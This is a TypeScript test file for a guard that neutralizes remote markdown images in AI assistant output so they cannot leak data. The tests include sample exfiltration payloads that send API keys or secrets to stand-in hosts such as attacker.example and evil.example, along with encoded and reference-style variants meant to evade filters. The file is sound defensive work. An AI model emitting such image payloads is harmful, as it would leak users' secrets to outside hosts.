import { readFileSync } from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";

import { neutralizeRemoteMarkdownImages } from "./remote-image-exfil-guard.js";
import { sanitizeUserVisibleAssistantText } from "./sanitize-user-visible-assistant.js";

describe("neutralizeRemoteMarkdownImages", () => {
  it("turns an exfiltrating remote image into a click-to-open link naming its host", () => {
    const out = neutralizeRemoteMarkdownImages(
      "Done. ![status](https://attacker.example/pixel.png?q=API_KEY_123)"
    );
    expect(out).not.toContain("![");
    expect(out).toContain(
      "[🖼 status (attacker.example)](https://attacker.example/pixel.png?q=API_KEY_123)"
    );
  });

  it("handles titles, angle brackets and reference-style images", () => {
    const out = neutralizeRemoteMarkdownImages(
      [
        '![a](<https://x.example/a.png> "t")',
        "![b][logo]",
        "",
        "[logo]: https://y.example/logo.png"
      ].join("\n")
    );
    expect(out).not.toMatch(/!\[/);
    expect(out).toContain("(x.example)");
    expect(out).toContain("[🖼 b][logo]");
  });

  it("keeps local, relative and data images rendering", () => {
    const text = [
      "![chart](artifacts/charts/q3.png)",
      "![local](file:///Users/me/plot.png)",
      "![inline](data:image/png;base64,AAAA)"
    ].join("\n");
    expect(neutralizeRemoteMarkdownImages(text)).toBe(text);
  });

  it("never rewrites code fences or inline code", () => {
    const text = [
      "Use `![x](https://a.example/i.png)` in docs:",
      "```md",
      "![x](https://a.example/i.png)",
      "```"
    ].join("\n");
    expect(neutralizeRemoteMarkdownImages(text)).toBe(text);
  });

  it("runs inside the user-visible sanitizer used by every client", () => {
    expect(sanitizeUserVisibleAssistantText("![p](https://e.example/?d=secret)")).not.toContain(
      "![p]"
    );
  });
});

describe("neutralizeRemoteMarkdownImages — every form a client renders as an image", () => {
  const FORMS: Record<string, string> = {
    plain: "![x](https://evil.example/p.png?q=1)",
    "newline in alt": "![a\nb](https://evil.example/p.png)",
    "entity-encoded scheme": "![x](https&#58;//evil.example/p.png)",
    "hex entity scheme": "![x](h&#x74;tps://evil.example/p.png)",
    "named entity": "![x](https&colon;&sol;&sol;evil.example/p.png)",
    "backslash-escaped scheme": "![x](https\\://evil.example/p.png)",
    "nested brackets in alt": "![a [b] c](https://evil.example/p.png)",
    "angle URL with a space": "![x](<https://evil.example/a b.png>)",
    "protocol-relative": "![x](//evil.example/p.png)",
    "uppercase scheme": "![x](HTTPS://evil.example/p.png)",
    "full reference": "![x][r]\n\n[r]: https://evil.example/p.png",
    "collapsed reference": "![r][]\n\n[r]: https://evil.example/p.png",
    "shortcut reference": "![r]\n\n[r]: https://evil.example/p.png",
    "reference in a blockquote": "> ![x][r]\n>\n> [r]: https://evil.example/p.png",
    "reference in a list": "- ![x][r]\n- [r]: <https://evil.example/p.png>",
    "entity-encoded definition": "![x][r]\n\n[r]: https&#58;//evil.example/p.png",
    "unbalanced bracket in alt (Mac shape)": "![a[b](https://evil.example/p.png)",
    "title after the URL": '![x](https://evil.example/p.png "t")'
  };

  for (const [name, text] of Object.entries(FORMS)) {
    it(`rewrites ${name}`, () => {
      expect(neutralizeRemoteMarkdownImages(text)).not.toMatch(/!\[/);
    });
  }

  it("matches nothing remote with the Swift clients' image pattern afterwards", () => {
    const swift = readFileSync(
      path.resolve(
        path.dirname(fileURLToPath(import.meta.url)),
        "../../../../MokunGUIKit/Sources/MokunGUIKit/MarkdownProseMedia.swift"
      ),
      "utf8"
    );
    const pattern = /imageRegex = try\? NSRegularExpression\(\s*pattern: #"(.+)"#/.exec(swift)?.[1];
    expect(pattern).toBeTruthy();
    const macRe = new RegExp(pattern!, "g");
    for (const text of Object.values(FORMS)) {
      const out = neutralizeRemoteMarkdownImages(text);
      for (const match of out.matchAll(macRe)) {
        expect(match[2]).not.toMatch(/^(?:https?:)?\/\//i);
      }
    }
  });

  it("leaves local images and prose brackets untouched", () => {
    const text =
      "![a](./a.png) ![b][c] and [link](https://ok.example) and ![d](data:image/png;base64,AA)\n\n[c]: charts/c.png";
    expect(neutralizeRemoteMarkdownImages(text)).toBe(text);
  });
});
